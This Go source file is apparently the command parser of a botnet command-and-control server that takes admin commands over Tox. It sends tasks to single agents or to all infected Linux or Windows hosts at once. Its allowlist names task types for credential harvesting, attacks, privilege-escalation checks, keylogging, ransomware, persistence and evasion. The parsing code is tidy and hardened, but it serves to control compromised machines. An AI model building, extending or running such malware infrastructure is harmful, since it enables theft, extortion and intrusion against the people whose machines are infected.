package toxnet

import (
	"bytes"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"regexp"
	"strconv"
	"strings"
	"unicode"
)

// command is the parsed, validated form of one admin message. Arguments are
// kept separate so logs never need to contain payload bodies.
type command struct {
	name       string
	envelope   bool
	envelopeID string
	agentID    string
	taskType   string
	payload    []byte
	osFilter   string // "", "linux" or "windows" for mass commands
	taskID     string
	taskLimit  int
	text       string // trimmed command text, used for idempotency derivation
}

type commandEnvelope struct {
	ID  string `json:"id"`
	Cmd string `json:"cmd"`
}

var jsonNumberRE = regexp.MustCompile(`^-?(0|[1-9][0-9]*)(\.[0-9]+)?([eE][+-]?[0-9]+)?$`)

// cutToken removes the first whitespace-delimited token and returns the rest
// with only its leading whitespace removed. The remainder keeps its internal
// spacing, which matters for JSON payload strings.
func cutToken(s string) (token, rest string) {
	s = strings.TrimLeftFunc(s, unicode.IsSpace)
	if s == "" {
		return "", ""
	}
	i := strings.IndexFunc(s, unicode.IsSpace)
	if i < 0 {
		return s, ""
	}
	return s[:i], strings.TrimLeftFunc(s[i:], unicode.IsSpace)
}

// parseCommand parses a plain-text command or a strict JSON envelope. Command
// names and task-type names are case-insensitive; ids are not rewritten.
func (r *Router) parseCommand(raw string) (*command, error) {
	text := strings.TrimSpace(raw)
	if text == "" {
		return nil, errors.New("empty command; use help")
	}
	cmdText := text
	cmd := &command{}
	if strings.HasPrefix(text, "{") {
		env, err := parseEnvelope(text)
		if err != nil {
			return nil, err
		}
		cmd.envelope = true
		cmd.envelopeID = env.ID
		cmdText = strings.TrimSpace(env.Cmd)
	}
	cmd.text = cmdText

	name, rest := cutToken(cmdText)
	name = strings.ToLower(name)
	cmd.name = name

	switch name {
	case "help", "stats", "list":
		if strings.TrimSpace(rest) != "" {
			return nil, fmt.Errorf("usage: %s", name)
		}
		return cmd, nil

	case "exec":
		agentID, afterAgent := cutToken(rest)
		typeRaw, payloadRest := cutToken(afterAgent)
		if agentID == "" || typeRaw == "" {
			return nil, errors.New("usage: exec <agent-id> <task-type> [json-payload-or-k=v...]")
		}
		if !validSafeID(agentID) {
			return nil, errors.New("invalid agent id")
		}
		taskType := strings.ToLower(typeRaw)
		if !isAllowedTaskType(taskType) {
			return nil, fmt.Errorf("task type %q is not allowed by the conservative Tox allowlist", sanitizeShort(taskType, 64))
		}
		payload, err := r.buildPayload(payloadRest)
		if err != nil {
			return nil, err
		}
		cmd.agentID = agentID
		cmd.taskType = taskType
		cmd.payload = payload
		return cmd, nil

	case "mass", "masslinux", "masswin":
		typeRaw, payloadRest := cutToken(rest)
		if typeRaw == "" {
			return nil, fmt.Errorf("usage: %s <task-type> [json-payload]", name)
		}
		taskType := strings.ToLower(typeRaw)
		if !isAllowedTaskType(taskType) {
			return nil, fmt.Errorf("task type %q is not allowed by the conservative Tox allowlist", sanitizeShort(taskType, 64))
		}
		payload, err := r.buildPayload(payloadRest)
		if err != nil {
			return nil, err
		}
		cmd.taskType = taskType
		cmd.payload = payload
		switch name {
		case "masslinux":
			cmd.osFilter = "linux"
		case "masswin":
			cmd.osFilter = "windows"
		}
		return cmd, nil

	case "cancel":
		id, extra := cutToken(rest)
		if id == "" || strings.TrimSpace(extra) != "" {
			return nil, errors.New("usage: cancel <task-id>")
		}
		if !validSafeID(id) {
			return nil, errors.New("invalid task id")
		}
		cmd.taskID = id
		return cmd, nil

	case "tasks":
		limit := defaultTaskLimit
		if rest != "" {
			limRaw, extra := cutToken(rest)
			if strings.TrimSpace(extra) != "" {
				return nil, errors.New("usage: tasks [limit]")
			}
			n, err := strconv.Atoi(limRaw)
			if err != nil || n < 1 || n > maxTaskLimit {
				return nil, fmt.Errorf("tasks limit must be between 1 and %d", maxTaskLimit)
			}
			limit = n
		}
		cmd.taskLimit = limit
		return cmd, nil

	default:
		return nil, errors.New("unknown command; use help")
	}
}

// parseEnvelope enforces the strict {"id":"...","cmd":"..."} shape. Extra
// fields, trailing JSON values, an empty cmd, or an unsafe id are rejected.
func parseEnvelope(raw string) (commandEnvelope, error) {
	var env commandEnvelope
	dec := json.NewDecoder(strings.NewReader(raw))
	dec.DisallowUnknownFields()
	if err := dec.Decode(&env); err != nil {
		return env, errors.New("invalid command envelope JSON")
	}
	if err := ensureJSONEOF(dec); err != nil {
		return env, errors.New("invalid command envelope JSON")
	}
	if strings.TrimSpace(env.Cmd) == "" {
		return env, errors.New("command envelope requires a non-empty cmd")
	}
	if env.ID != "" && !validEnvelopeID(env.ID) {
		return env, fmt.Errorf("envelope id must be 1-%d characters of [A-Za-z0-9_.:-]", maxEnvelopeIDLen)
	}
	return env, nil
}

func ensureJSONEOF(dec *json.Decoder) error {
	var extra any
	if err := dec.Decode(&extra); err != io.EOF {
		if err == nil {
			return errors.New("unexpected trailing JSON value")
		}
		return err
	}
	return nil
}

func validEnvelopeID(id string) bool {
	if len(id) == 0 || len(id) > maxEnvelopeIDLen {
		return false
	}
	for i := 0; i < len(id); i++ {
		c := id[i]
		if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '_' || c == '.' || c == ':' || c == '-' {
			continue
		}
		return false
	}
	return true
}

func validSafeID(s string) bool {
	if len(s) == 0 || len(s) > maxSafeIDLen {
		return false
	}
	for i := 0; i < len(s); i++ {
		c := s[i]
		if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '_' || c == '.' || c == ':' || c == '-' {
			continue
		}
		return false
	}
	return true
}

// isAllowedTaskType is the conservative allowlist applied before anything
// reaches the store. It intentionally mirrors a subset of the API's allowed
// types (for example, local_privesc_run is not exposed over Tox).
func isAllowedTaskType(t string) bool {
	if t == "" || len(t) > maxTaskTypeLen {
		return false
	}
	switch t {
	case "noop", "ping", "telemetry", "local_privesc_check", "update", "attack", "harvest_credentials":
		return true
	}
	for _, prefix := range []string{"persist_", "evasion_", "keylog_", "ransom_"} {
		if strings.HasPrefix(t, prefix) && len(t) > len(prefix) {
			return validTaskTypeChars(t)
		}
	}
	return false
}

func validTaskTypeChars(t string) bool {
	if len(t) == 0 || len(t) > maxTaskTypeLen {
		return false
	}
	if t[0] < 'a' || t[0] > 'z' {
		return false
	}
	for i := 0; i < len(t); i++ {
		c := t[i]
		if (c >= 'a' && c <= 'z') || (c >= '0' && c <= '9') || c == '_' {
			continue
		}
		return false
	}
	return true
}

func validPayloadKey(k string) bool {
	if len(k) == 0 || len(k) > 64 {
		return false
	}
	c := k[0]
	if !((c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || c == '_') {
		return false
	}
	for i := 1; i < len(k); i++ {
		c = k[i]
		if (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '_' || c == '.' || c == '-' {
			continue
		}
		return false
	}
	return true
}

// buildPayload accepts either a strict JSON object or space-separated k=v
// scalar pairs. Every result is valid JSON and bounded by maxPayload.
func (r *Router) buildPayload(rest string) ([]byte, error) {
	rest = strings.TrimSpace(rest)
	if rest == "" {
		return []byte("{}"), nil
	}
	if len(rest) > r.maxPayload {
		return nil, fmt.Errorf("payload exceeds %d bytes", r.maxPayload)
	}
	if rest[0] == '{' {
		if err := validateStrictJSONObject([]byte(rest)); err != nil {
			return nil, fmt.Errorf("invalid JSON payload: %v", err)
		}
		return []byte(rest), nil
	}

	tokens := strings.Fields(rest)
	if len(tokens) == 0 {
		return []byte("{}"), nil
	}
	if len(tokens) > maxPayloadPairs {
		return nil, fmt.Errorf("payload has more than %d key=value pairs", maxPayloadPairs)
	}
	obj := make(map[string]any, len(tokens))
	for _, tok := range tokens {
		key, rawValue, ok := strings.Cut(tok, "=")
		if !ok {
			return nil, errors.New("invalid payload: expected a JSON object or space-separated key=value pairs")
		}
		if !validPayloadKey(key) {
			return nil, errors.New("invalid payload key")
		}
		if _, dup := obj[key]; dup {
			return nil, fmt.Errorf("duplicate payload key %q", key)
		}
		value, err := parseScalar(rawValue)
		if err != nil {
			return nil, fmt.Errorf("invalid value for payload key %q", key)
		}
		obj[key] = value
	}
	b, err := json.Marshal(obj)
	if err != nil {
		return nil, errors.New("could not encode payload")
	}
	if len(b) > r.maxPayload {
		return nil, fmt.Errorf("payload exceeds %d bytes after encoding", r.maxPayload)
	}
	return b, nil
}

// parseScalar accepts true/false/null, JSON numbers, JSON quoted strings, and
// bare non-whitespace strings. Objects/arrays are rejected in shorthand form.
func parseScalar(v string) (any, error) {
	switch v {
	case "true":
		return true, nil
	case "false":
		return false, nil
	case "null":
		return nil, nil
	case "":
		return "", nil
	}
	if v[0] == '"' {
		var s string
		if err := json.Unmarshal([]byte(v), &s); err != nil {
			return nil, err
		}
		return s, nil
	}
	if v[0] == '{' || v[0] == '[' {
		return nil, errors.New("nested JSON values are not allowed in key=value shorthand")
	}
	if jsonNumberRE.MatchString(v) {
		return json.Number(v), nil
	}
	return v, nil
}

// validateStrictJSONObject checks that data is exactly one JSON object, with
// bounded nesting and no duplicate object keys at any depth.
func validateStrictJSONObject(data []byte) error {
	dec := json.NewDecoder(bytes.NewReader(data))
	dec.UseNumber()
	if err := validateJSONValue(dec, 0, true); err != nil {
		return err
	}
	if err := ensureJSONEOF(dec); err != nil {
		return errors.New("trailing data after JSON value")
	}
	return nil
}

func validateJSONValue(dec *json.Decoder, depth int, top bool) error {
	if depth > maxJSONDepth {
		return errors.New("JSON nesting too deep")
	}
	tok, err := dec.Token()
	if err != nil {
		return err
	}
	delim, ok := tok.(json.Delim)
	if !ok {
		if top {
			return errors.New("top-level JSON value must be an object")
		}
		return nil
	}
	switch delim {
	case '{':
		seen := make(map[string]struct{})
		for dec.More() {
			keyTok, err := dec.Token()
			if err != nil {
				return err
			}
			key, ok := keyTok.(string)
			if !ok {
				return errors.New("invalid object key")
			}
			if _, dup := seen[key]; dup {
				return errors.New("duplicate object key")
			}
			seen[key] = struct{}{}
			if err := validateJSONValue(dec, depth+1, false); err != nil {
				return err
			}
		}
		end, err := dec.Token()
		if err != nil {
			return err
		}
		if end != json.Delim('}') {
			return errors.New("unterminated JSON object")
		}
	case '[':
		for dec.More() {
			if err := validateJSONValue(dec, depth+1, false); err != nil {
				return err
			}
		}
		end, err := dec.Token()
		if err != nil {
			return err
		}
		if end != json.Delim(']') {
			return errors.New("unterminated JSON array")
		}
	default:
		return errors.New("unexpected JSON delimiter")
	}
	return nil
}
